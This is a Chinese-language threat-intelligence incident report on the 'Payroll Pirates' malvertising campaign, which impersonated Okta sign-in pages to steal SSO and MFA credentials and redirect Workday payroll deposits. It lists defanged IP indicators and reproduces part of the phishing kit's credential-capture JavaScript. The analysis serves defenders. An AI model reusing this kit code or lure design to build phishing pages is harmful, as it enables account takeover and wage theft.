# [事件] Payroll Pirates恶意广告仿冒Okta登录组件窃取SSO篡改Workday薪资

* **攻击类型**：密码框诱导（Google 恶意搜索广告劫持 + 仿冒企业 Okta Sign-In Widget 单点登录钓鱼 + Workday 薪资账户接管篡改）
* **活跃时间与地区**：2024 年 8 月起持续活跃，重点分析波次为 2025 年 4 月（IOC 观测窗口为 2025-04-14 至 2025-04-22）· 面向批发贸易、金融银行、零售、建筑工程、交通运输及政府机构员工（含 Okta 客户，账号接管代理集中于美国运营商住宅与 VPN IP）· 原文未披露具体受害人数与涉案总金额，共披露 5 个钓鱼托管 IP 与 13 个账号接管 IP
* **涉事软件与样本**：攻击团伙 `O-TA-054`（别名 `Payroll Pirates`）；仿冒目标涵盖企业内部 `Okta Sign-In Widget`、`Workday`、银行门户、员工福利奖励平台、政府自助服务网站（如搜索结果截图仿冒 `Alaskas Portal` 与 `Oneid`），以及人力资源与薪酬平台 `MyPAU`、`Kaiser HR`（Kaiser 员工门户）、`PrimePoint HR`、`Streamline Payroll`、`Dayforce`、`HCMBamboo HR`；钓鱼托管基础设施：`172.67.148[.]2`（AS13335 Cloudflare）、`77.37.76[.]235`（AS47583 Hostinger）、`67.205.29[.]179`（AS26347 New Dream Network）、`147.93.54[.]103`（AS47583 Hostinger）、`178.218.166[.]217`（AS12417 Plus Hosting Grupa）；钓鱼套件路径与接口：`/online/` 目录、`xxx.php`、`check.php`、jQuery 3.7.0；账号接管来源 IP（VPN 与住宅代理）：`104.136.213[.]185`、`12.183.232[.]42`、`160.7.237[.]192`、`162.251.115[.]229`、`168.235.210[.]141`、`172.220.33[.]240`、`174.68.140[.]219`、`212.102.44[.]112`、`45.48.112[.]118`、`45.49.235[.]225`、`71.224.199[.]104`、`74.101.135[.]58`、`98.54.180[.]132`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（Google 恶意搜索广告截流）

* **行为序列与强迫交互**：
  1. 攻击团伙 `O-TA-054`（`Payroll Pirates`）针对银行金融、人力资源与薪酬外包服务（`MyPAU`、`Kaiser HR`、`PrimePoint HR`、`Streamline Payroll`、`Dayforce`、`HCMBamboo HR`）、员工福利及政府自助网站购买 Google 搜索广告（Malvertising）。
  2. 恶意赞助广告使用与目标企业或政府门户高度相似的仿冒域名（look-alike domains），置顶展示在搜索结果页面最上方（报告截图示例包括仿冒 `Alaskas Portal` 与 `Oneid` 的搜索结果）。
  3. 企业员工在搜索引擎中查找公司 HR、薪酬门户或自助服务入口时，误点击置顶赞助广告并被跳转至攻击者托管的钓鱼站点。
* **真实诱骗原话 / 界面文案**：原文未披露恶意搜索广告的具体逐字标题与摘要文案（仅通过截图标识其仿冒 `Alaskas Portal` 与 `Oneid` 等门户的赞助搜索结果）。

#### 阶段 2：诱导进入与落地页掩护（良性根路径混淆 + `/online/` 仿冒组件页）

* **行为序列与强迫交互**：
  1. 钓鱼服务器根目录通常部署一个看似无害的良性着陆页，并根据目标行业定制主题变体（如零售 retail、员工门户 workforce、福利奖励 reward），以此作为混淆手段规避自动化扫描与安全审核。
  2. 真正的钓鱼登录页面隐藏在 `/online/` 子路径下，高仿目标企业定制版的 `Okta Sign-In Widget`（包含企业视觉样式与登录框架），使员工误以为已进入本公司合法单点登录（SSO）入口。
* **真实诱骗原话 / 界面文案**：原文未披露良性主题着陆页及 `/online/` 仿冒登录页的逐字文本。

#### 阶段 3：端内强迫交互与凭据/MFA 窃取（两步式输入 + `check.php` 服务端状态轮询）

* **行为序列与强迫交互**：
  1. 该钓鱼套件未采用中间人（AitM）反向代理，而是直接通过前端 JavaScript 与 AJAX 采集凭据，由服务端配合状态追踪完成多因素认证（MFA）诱导。
  2. **第一步（账号输入）**：页面默认展示 `.loginBlock` 用户名输入框（`#input28`）。受害者输入用户名并点击 `#nextButton` 后，脚本校验 `username.length > 3`，随即隐藏 `.loginBlock`、显示 `.passBlock`，并将输入的用户名写入 `.identifier` 区域，模拟 Okta 两步式登录体验。
  3. **第二步（密码捕获）**：受害者在 `#input77` 输入密码（支持点击 `.button-show` 切换明文/密文显示），点击 `#loginButton` 提交；脚本随即禁用 `#loginButton` 防止重复点击，并通过 POST 请求将用户名与密码发送至后台 `xxx.php`。
  4. **第三步（动态 MFA 诱导）**：初始提交后，前端周期性轮询 `check.php` 接口以获取服务端下发的下一步指令；根据 `check.php` 返回状态，页面动态弹出对应的 MFA 验证区块，诱导受害者输入短信/语音验证码（`.phoneMethodsBlock` / `.phoneCodeBlock`）、Okta 一次性动态码（`.oktaCodeBlock`）或确认 Okta Push 推送（`.oktaPushBlock`），且支持通过 `.js-switchAuthenticator` 切换认证方式；若出现异常，页面触发 `.js-cancel` 执行 `location.reload()` 重新加载。
* **真实诱骗原话 / 界面文案**：原文仅通过前端脚本源码披露交互流程与各验证区块名称，未摘录仿冒 Okta 登录框及 MFA 提示框的逐字界面文案。

#### 阶段 4：窃密、盗刷与收割（跨节点接管 SSO 并篡改 Workday 薪资银行信息）

* **行为序列与强迫交互**：
  1. 获取员工 SSO 账号密码与 MFA 凭证后，攻击者混合使用 VPN 与美国多家ISP住宅代理 IP（如 Charter、AT&T、Cox、Comcast、Verizon 等，2025-04-14 至 2025-04-18 期间观测到 13 个登录 IP）登录并接管受害员工账号，借此提高匿名性并规避基于异常网络位置的检测。
  2. 接管员工账号后，攻击者横向进入企业 `Workday` 应用（或在同类目标中进入 HR 薪酬系统、失业救济金、健康储蓄账户 HSA、退休金账户），将受害者的收款银行账户与工资直存信息修改为攻击者控制账户，从而截流盗取受害员工薪资与资金。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **钓鱼套件结构与接口设计**：根目录托管随目标行业（retail / workforce / reward）变化的良性主题页用于混淆；真实钓鱼页位于 `/online/`；前端引入 `jQuery 3.7.0` 并拦截所有 `<a>` 标签默认跳转（`e.preventDefault()`），凭据通过 POST 发往 `xxx.php`，随后通过周期性 AJAX 轮询 `check.php` 由服务端同步控制多因素认证阶段展示（支持电话短信/语音、Okta Code 与 Okta Push 切换）。
* **核心凭据采集 JavaScript 片段（Okta Threat Intelligence 报告 Figure 1 还原）**：

```html
<script type="text/javascript" src="https://code.jquery.com/jquery-3.7.0.min.js"></script>
<script type="text/javascript">
$('a').click(function(e){
    e.preventDefault();
});

$('#input36').click(function(){
    $('label[for='+ this.id +']').toggleClass('checked');
});

$(document).on("click", '#nextButton', function(e) {
    e.preventDefault();
    var username = $('#input28').val();
    if(username.length > 3) {
        console.log(username);
        $('.loginBlock').hide();
        $('.passBlock').show();
        $('.identifier').html(username);
    } else {
        return;
    }
});

$('.button-show').click(function(){
    var type = $('#input77').attr('type');
    if(type == "text"){
        $('#input77').attr('type','password');
    } else {
        $('#input77').attr('type','text');
    }
});

$(document).on('click', '.js-cancel', function(e) {
    location.reload();
});

$(document).on('click', '.js-switchAuthenticator', function(e) {
    $('.methodBlock').show();
    $('.phoneMethodsBlock').hide();
    $('.phoneCodeBlock').hide();
    $('.oktaCodeBlock').hide();
    $('.oktaPushBlock').hide();
});

$(document).on("click", '#loginButton', function(e) {
    e.preventDefault();
    var username = $('#input28').val();
    var password = $('#input77').val();
    if(username.length > 3 && password.length > 3) {
        $('#loginButton').attr('disabled','disabled');
        console.log(username,password);
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Okta Threat Intelligence: Malvertising Targets Payroll Accounts](https://www.okta.com/blog/threat-intelligence/malvertising-phishing-attacks-target-payroll-accounts)
